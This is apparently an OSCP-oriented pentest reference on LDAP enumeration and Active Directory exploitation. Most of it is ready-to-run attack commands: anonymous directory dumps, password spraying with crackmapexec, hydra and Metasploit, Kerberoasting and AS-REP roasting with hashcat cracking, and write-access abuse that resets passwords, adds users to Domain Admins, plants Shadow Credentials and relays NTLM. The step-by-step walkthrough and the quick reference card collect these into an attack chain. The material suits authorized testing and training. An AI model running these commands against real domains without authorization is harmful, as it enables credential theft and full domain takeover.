# LDAP Enumeration & Exploitation 

> **Scope:** LDAP (port 389/636/3268/3269) from discovery through anonymous bind, credentialed enumeration with ldapsearch/windapsearch/ldapdomaindump, attribute-based data extraction, write-access abuse, and chaining findings into AD compromise (Kerberoasting, AS-REP roasting, password spraying). `<ATTACKER_IP>` = your machine, `<TARGET_IP>` = the box you're testing (usually a Domain Controller).

---

## Table of Contents

1. [What is LDAP — The Concept](#1-what-is-ldap--the-concept)
2. [Step 1 — Port Discovery](#2-step-1--port-discovery)
3. [Step 2 — Anonymous Bind Check](#3-step-2--anonymous-bind-check)
4. [Step 3 — Enumeration with ldapsearch](#4-step-3--enumeration-with-ldapsearch)
5. [Step 4 — Reading the DIT (Distinguished Names Explained)](#5-step-4--reading-the-dit-distinguished-names-explained)
6. [Step 5 — High-Value Attributes to Check Manually](#6-step-5--high-value-attributes-to-check-manually)
7. [Step 6 — Automated Tools](#7-step-6--automated-tools)
8. [Step 7 — Credential Brute Force / Password Spraying via LDAP](#8-step-7--credential-brute-force--password-spraying-via-ldap)
9. [Step 8 — Write Access Abuse](#9-step-8--write-access-abuse)
10. [Step 9 — LDAPS / Channel Binding Considerations](#10-step-9--ldaps--channel-binding-considerations)
11. [Known Vulnerabilities & CVEs](#11-known-vulnerabilities--cves)
12. [Chaining Findings to Further Compromise](#12-chaining-findings-to-further-compromise)
13. [Full Attack Walkthrough](#13-full-attack-walkthrough)
14. [Quick Reference Card](#14-quick-reference-card)

---

## 1. What is LDAP — The Concept

**LDAP (Lightweight Directory Access Protocol)** is how clients query a directory service — in almost every OSCP/AD context, that directory service is **Active Directory**. Every user, group, computer, OU, GPO, and their attributes (passwords hashes excluded, but tons of metadata included) lives in the AD database and is queried over LDAP.

```
Client (you) --LDAP query (TCP 389/636)--> Domain Controller
                <--directory data (users, groups, computers, attributes)--
```

**Authentication models:**
```
Anonymous bind -> no credentials at all, sometimes still allowed (misconfiguration, very high value)
Simple bind    -> plaintext username + password over the wire (use LDAPS/636 or it's sniffable)
SASL/Kerberos  -> ticket-based, what domain-joined clients normally use
```

**Why LDAP matters in pentesting:** it is the single richest source of Active Directory reconnaissance available pre-auth or with any low-privileged account. A successful query can dump the entire user/group/computer list, password policy, group memberships (who's a Domain Admin), service accounts with SPNs set (Kerberoastable), and sometimes plaintext hints left in the `description` field by lazy admins. Everything you pull here feeds directly into Kerberoasting, AS-REP roasting, password spraying, and BloodHound-style attack path mapping.

---

## 2. Step 1 — Port Discovery

```bash
# Standard LDAP scan -- always check all four ports, not just 389
nmap -p 389,636,3268,3269 -sV <TARGET_IP>

# Full TCP + service/version detection
nmap -sV -sC -p 389,636,3268,3269 <TARGET_IP>

# LDAP-specific nmap scripts (rootDSE dump, anonymous search, general info)
nmap -n -sV --script "ldap* and not brute" -p 389 <TARGET_IP>

# Individual useful scripts
nmap --script ldap-rootdse -p 389 <TARGET_IP>       # server info without auth
nmap --script ldap-search -p 389 <TARGET_IP>        # attempts a search, shows if anon bind works

# Confirm it's actually a Domain Controller (port 389 + 88 + 445 + 3268 together = high confidence DC)
nmap -p 53,88,135,139,389,445,464,593,636,3268,3269 -sV <TARGET_IP>
```

**Port meaning cheat-sheet:**

| Port | Meaning |
|---|---|
| 389 | LDAP (plaintext) |
| 636 | LDAPS (LDAP over SSL/TLS) |
| 3268 | Global Catalog (LDAP, searches ALL domains in forest) |
| 3269 | Global Catalog over SSL |

---

## 3. Step 2 — Anonymous Bind Check

**The single first thing to try — always, before anything else.** Many DCs (especially in labs, and more real-world environments than you'd expect) still allow unauthenticated reads.

```bash
# Attempt an anonymous bind and grab naming contexts (this tells you the base DN)
ldapsearch -H ldap://<TARGET_IP> -x -s base namingcontexts
# -x        = simple auth (as opposed to SASL)
# no -D/-w  = no bind DN / no password = anonymous
# -s base   = search scope "base" only, just get rootDSE info, don't walk the tree yet

# If that returns a namingContexts value like "DC=corp,DC=local" -> anonymous bind works.
# If it errors out with "Can't contact LDAP server" or an auth error -> anon bind is likely disabled,
# move to credentialed enumeration (Step 3 onward) once you have ANY valid creds.
```

```bash
# Windows/impacket equivalent check
python3 -c "
from ldap3 import Server, Connection, ALL
s = Server('<TARGET_IP>', get_info=ALL)
c = Connection(s)
c.bind()
print(c.result)
print(s.info)
"
```

---

## 4. Step 3 — Enumeration with ldapsearch

`ldapsearch` is the core tool — it queries the Directory Information Tree (DIT), same role `snmpwalk` plays for SNMP.

```bash
# Grab the RootDSE (server info, supported controls, naming contexts) -- no creds needed usually
ldapsearch -H ldap://<TARGET_IP> -x -s base -b "" "(objectclass=*)"

# Full anonymous dump of the entire directory (only works if anon bind is allowed)
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" > ldap_dump.txt
# -b   = base DN to search from (the whole domain tree here)
# Output is huge -- always redirect to a file and grep later

grep -i "description\|pass\|pwd" ldap_dump.txt

# Authenticated bind (once you have ANY valid domain creds, even a low-priv user)
ldapsearch -H ldap://<TARGET_IP> -x -D "corp\username" -w 'Password123' -b "DC=corp,DC=local"
# -D  = bind DN (the account you're authenticating as)
# -w  = password (plaintext -- use LDAPS/636 in real engagements to avoid sniffing your own creds)

# LDAPS variant (encrypted, use if 636 is open and you have working creds)
ldapsearch -H ldaps://<TARGET_IP> -x -D "corp\username" -w 'Password123' -b "DC=corp,DC=local"
```

---

## 5. Step 4 — Reading the DIT (Distinguished Names Explained)

**The concept:** every object in AD has a **Distinguished Name (DN)** — a full path describing exactly where it sits in the tree, e.g. `CN=John Smith,OU=IT,DC=corp,DC=local`. Filters use LDAP query syntax to search by attribute:

```
(objectClass=user)                  -> all user objects
(objectClass=group)                 -> all group objects
(objectClass=computer)              -> all computer objects
(&(objectClass=user)(admincount=1)) -> AND filter: users AND admincount=1 (privileged accounts)
(servicePrincipalName=*)            -> any object with an SPN set (Kerberoastable)
```

```bash
# Example: search only within the IT OU instead of the whole domain
ldapsearch -H ldap://<TARGET_IP> -x -b "OU=IT,DC=corp,DC=local" "(objectClass=user)"

# Limit which attributes come back (faster, cleaner output) -- list them after the filter
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName description
```

---

## 6. Step 5 — High-Value Attributes to Check Manually

| Attribute / Filter | What It Returns | Why It Matters |
|---|---|---|
| `sAMAccountName` | Username | Base for every follow-on attack (spray, roast, brute) |
| `description` | Free-text notes field | **Admins frequently leave plaintext passwords/hints here** |
| `memberOf` | Group memberships | Privilege mapping — who's in what group |
| `(cn=Domain Admins)` -> `member` | Domain Admin group members | Direct list of your highest-value targets |
| `adminCount=1` | Flags protected/privileged accounts | Fast way to find high-value accounts without walking every group |
| `servicePrincipalName=*` | Accounts with SPNs set | **Kerberoastable** — request their TGS ticket, crack offline |
| `userAccountControl` | Account flags (bitmask) | Reveals `DONT_REQ_PREAUTH` (AS-REP roastable), disabled accounts, etc. |
| `pwdLastSet` | Last password change (Windows FILETIME) | Password policy / staleness recon |
| `lastLogon` / `lastLogonTimestamp` | Last login time | Identify active vs stale/service accounts |
| `userPassword` | Rare — literal password attribute | Misconfigured/legacy systems only, but jackpot if present |
| `gPCFileSysPath` | GPO file paths on SYSVOL | Can lead to `Groups.xml` cpassword extraction |

```bash
# Description field grep -- do this on EVERY LDAP engagement, costs nothing, wins constantly
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(objectClass=user)" description | grep -i description -A1

# Domain Admins group membership
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(&(objectClass=group)(cn=Domain Admins))" member

# Kerberoastable accounts -- ANY object with a servicePrincipalName set
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(servicePrincipalName=*)" sAMAccountName servicePrincipalName

# AS-REP roastable accounts -- userAccountControl bit for DONT_REQ_PREAUTH is 4194304
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(userAccountControl:1.2.840.113556.1.4.803:=4194304)" sAMAccountName

# adminCount=1 -- privileged/protected accounts without needing to walk every group
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(&(objectClass=user)(adminCount=1))" sAMAccountName
```

---

## 7. Step 6 — Automated Tools

```bash
# windapsearch -- purpose-built AD-over-LDAP enumeration, very OSCP-friendly output
git clone https://github.com/ropnop/windapsearch
cd windapsearch

python3 windapsearch.py --dc-ip <TARGET_IP> -u ''                       # anonymous test
python3 windapsearch.py --dc-ip <TARGET_IP> -u 'user' -p 'pass' -U      # all users
python3 windapsearch.py --dc-ip <TARGET_IP> -u 'user' -p 'pass' --da    # Domain Admins
python3 windapsearch.py --dc-ip <TARGET_IP> -u 'user' -p 'pass' --privileged-users  # all adminCount=1

# ldapdomaindump -- generates browsable HTML/JSON/grep-able reports of the WHOLE domain
pip3 install ldapdomaindump
ldapdomaindump -u 'corp\username' -p 'Password123' ldap://<TARGET_IP> -o /path/output/
# Open domain_users.html in a browser -- gives you users, groups, computers, policy in a readable table

# enum4linux-ng -- SMB+LDAP combo enumeration, good early recon step
enum4linux-ng -A <TARGET_IP>

# rpcclient -- complements LDAP, useful when SMB null/guest sessions are open too
rpcclient -U "" -N <TARGET_IP>
rpcclient $> enumdomusers
rpcclient $> querygroup 0x200

# Impacket GetADUsers -- Kerberos-flavored user enumeration, works with just a base user or -no-pass
python3 GetADUsers.py -all -no-pass corp.local/ -dc-ip <TARGET_IP>

# BloodHound-python -- pulls LDAP data and builds full attack-path graphs (run after basic enum confirms creds work)
bloodhound-python -u 'username' -p 'Password123' -d corp.local -ns <TARGET_IP> -c All
```

---

## 8. Step 7 — Credential Brute Force / Password Spraying via LDAP

```bash
# LDAP itself is a valid protocol for testing credentials (as good a target as SMB/WinRM for spraying)

# Password spray one password against many usernames (safer -- avoids lockout vs per-user brute force)
crackmapexec ldap <TARGET_IP> -u users.txt -p 'Summer2026!' --continue-on-success

# kerbrute -- validates usernames pre-auth via Kerberos (doesn't touch LDAP directly but feeds it)
kerbrute userenum -d corp.local --dc <TARGET_IP> usernames.txt

# Metasploit LDAP login scanner
msfconsole
use auxiliary/scanner/ldap/ldap_login
set RHOSTS <TARGET_IP>
set USER_FILE users.txt
set PASS_FILE passwords.txt
run

# Hydra (works, but crackmapexec/kerbrute are generally preferred for AD engagements)
hydra -L users.txt -P passwords.txt ldap://<TARGET_IP>
```

> **Lockout warning:** always check the domain password policy (`ldapdomaindump` or `net accounts /domain` if you have a session) BEFORE spraying, to avoid locking out every account in the domain.

---

## 9. Step 8 — Write Access Abuse

Anonymous/low-priv write access to LDAP is rare but devastating when found — always test it.

```bash
# Test if your current bind has WRITE access -- attempt to modify a harmless attribute first
ldapmodify -H ldap://<TARGET_IP> -x -D "corp\username" -w 'Password123' <<EOF
dn: CN=Test User,OU=IT,DC=corp,DC=local
changetype: modify
replace: description
description: write-access-test
EOF

# If your account has GenericWrite/GenericAll over another object (found via BloodHound),
# classic abuse chains include:

# 1. Reset another user's password (if you have that specific right on the object)
python3 impacket-owneredit / impacket-changepasswd -newpass 'NewPass123!' \
  -altservice ldap 'corp.local/username:Password123'@<TARGET_IP> -target-ip <TARGET_IP>

# 2. Add yourself to a privileged group (if WriteMember right is present)
python3 bloodyAD.py -d corp.local -u username -p 'Password123' --host <TARGET_IP> \
  add groupMember "Domain Admins" username

# 3. Shadow Credentials attack -- add a "shadow" msDS-KeyCredentialLink to get a cert for the target
#    (requires GenericWrite on the target account)
python3 pywhisker.py -d corp.local -u username -p 'Password123' \
  --target victimuser --action add
```

---

## 10. Step 9 — LDAPS / Channel Binding Considerations

```bash
# Check if LDAPS (636) is available and required
nmap -p 636 -sV --script ssl-cert,ssl-enum-ciphers <TARGET_IP>

# If LDAP Signing/Channel Binding is enforced, plaintext simple-bind auth over 389 may be rejected
# -- switch to LDAPS or SASL/GSSAPI (Kerberos) instead
ldapsearch -H ldaps://<TARGET_IP> -x -D "corp\username" -w 'Password123' -b "DC=corp,DC=local"

# NTLM relay to LDAP/LDAPS is a well-known escalation path when signing isn't enforced
# (out of scope for pure enumeration, but worth noting as the natural next step -- see ntlmrelayx)
ntlmrelayx.py -t ldaps://<TARGET_IP> --escalate-user username
```

---

## 11. Known Vulnerabilities & CVEs

| CVE / Issue | Description |
|---|---|
| Anonymous bind enabled | Not a CVE — pure misconfiguration, but the single most common real-world finding, especially in labs |
| Missing LDAP signing / channel binding | Enables NTLM relay to LDAP/LDAPS for privilege escalation |
| CVE-2020-1472 (Zerologon) | Not LDAP itself, but commonly chained via Netlogon after LDAP recon identifies the DC |
| CVE-2017-8563 | LDAP-related privilege escalation via NTLM downgrade in AD |
| Weak/default service account passwords found via Kerberoasting | Not a CVE — but the #1 outcome of LDAP-driven SPN enumeration |

```bash
searchsploit ldap
searchsploit "active directory"
```

---

## 12. Chaining Findings to Further Compromise

```bash
# Kerberoastable users found via LDAP SPN query -> request TGS tickets and crack offline
python3 GetUserSPNs.py corp.local/username:Password123 -dc-ip <TARGET_IP> -request
hashcat -m 13100 spn_hashes.txt /usr/share/wordlists/rockyou.txt

# AS-REP roastable users found via userAccountControl filter -> request AS-REP, crack offline
python3 GetNPUsers.py corp.local/ -usersfile asrep_users.txt -no-pass -dc-ip <TARGET_IP>
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Plaintext creds/hints found in description fields -> try directly
crackmapexec smb <TARGET_IP> -u found_user -p 'found_password_from_description'

# Usernames enumerated via LDAP -> feed into password spraying
crackmapexec smb <TARGET_IP> -u users.txt -p 'Password123' --continue-on-success

# Full domain dump (ldapdomaindump / bloodhound-python) -> import into BloodHound GUI
# and map shortest path to Domain Admins from your current foothold
```

---

## 13. Full Attack Walkthrough

**Scenario:** TCP 389 open on what looks like a Domain Controller.

**Step 1 — Confirm anonymous bind:**
```bash
ldapsearch -H ldap://<TARGET_IP> -x -s base namingcontexts
# namingcontexts: DC=corp,DC=local   -> anonymous bind WORKS
```

**Step 2 — Full anonymous dump, save to file:**
```bash
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" > ldap_dump.txt
```

**Step 3 — Grep description fields for creds/hints:**
```bash
grep -i description -A1 ldap_dump.txt
# description: Temp pass for helpdesk resets - Summer2026!
```

**Step 4 — Enumerate users and check for Kerberoastable accounts:**
```bash
ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" "(servicePrincipalName=*)" sAMAccountName
# sAMAccountName: svc-sql
```

**Step 5 — Use the leaked credential to authenticate and pull SPN hash:**
```bash
python3 GetUserSPNs.py corp.local/helpdesk:'Summer2026!' -dc-ip <TARGET_IP> -request
hashcat -m 13100 svc-sql.hash /usr/share/wordlists/rockyou.txt
```

**Step 6 — Post-access:**
```bash
crackmapexec smb <TARGET_IP> -u svc-sql -p 'cracked_password'
```

---

## 14. Quick Reference Card

```
====================================================================
 LDAP ENUMERATION & EXPLOITATION — OSCP QUICK REFERENCE
====================================================================
 <ATTACKER_IP> = your machine     <TARGET_IP> = box being tested
====================================================================

[DISCOVERY]
  nmap -p 389,636,3268,3269 -sV <TARGET_IP>
  nmap --script ldap-rootdse -p 389 <TARGET_IP>

[ANONYMOUS BIND -- ALWAYS TRY FIRST]
  ldapsearch -H ldap://<TARGET_IP> -x -s base namingcontexts

[FULL DUMP]
  ldapsearch -H ldap://<TARGET_IP> -x -b "DC=corp,DC=local" > dump.txt
  grep -i "description\|pass\|pwd" dump.txt

[AUTHENTICATED BIND]
  ldapsearch -H ldap://<TARGET_IP> -x -D "corp\user" -w 'Pass123' -b "DC=corp,DC=local"

[HIGH-VALUE FILTERS]
  (objectClass=user)                                   all users
  (objectClass=group)                                  all groups
  (&(objectClass=group)(cn=Domain Admins)) member       DA members
  (servicePrincipalName=*)                              *** Kerberoastable ***
  (userAccountControl:1.2.840.113556.1.4.803:=4194304)  *** AS-REP roastable ***
  (&(objectClass=user)(adminCount=1))                   privileged accounts

[AUTOMATED TOOLS]
  windapsearch.py --dc-ip <TARGET_IP> -u user -p pass --da
  ldapdomaindump -u 'corp\user' -p pass ldap://<TARGET_IP> -o out/
  bloodhound-python -u user -p pass -d corp.local -ns <TARGET_IP> -c All

[SPRAY / BRUTE]
  crackmapexec ldap <TARGET_IP> -u users.txt -p 'Password1' --continue-on-success
  kerbrute userenum -d corp.local --dc <TARGET_IP> users.txt

[WRITE ACCESS TEST]
  ldapmodify -H ldap://<TARGET_IP> -x -D "corp\user" -w pass  (harmless attribute first)

[CHAIN FINDINGS]
  SPN found       -> GetUserSPNs.py ... -request  -> hashcat -m 13100
  AS-REP roastable -> GetNPUsers.py ... -no-pass   -> hashcat -m 18200
  description creds -> try directly via crackmapexec/ssh/winrm
  Full dump         -> import into BloodHound, map path to Domain Admins

[KEY TAKEAWAY]
  Always try anonymous bind first -- costs nothing, works surprisingly
  often in labs. The description attribute and any SPN-set account are
  your two highest-value queries: admins leak passwords in the former,
  and any SPN is a free offline-crackable hash via the latter.
====================================================================
```

---

*This document is for authorized penetration testing, OSCP exam preparation, and CTF/lab competitions only. Always obtain written permission before testing systems you do not own.*
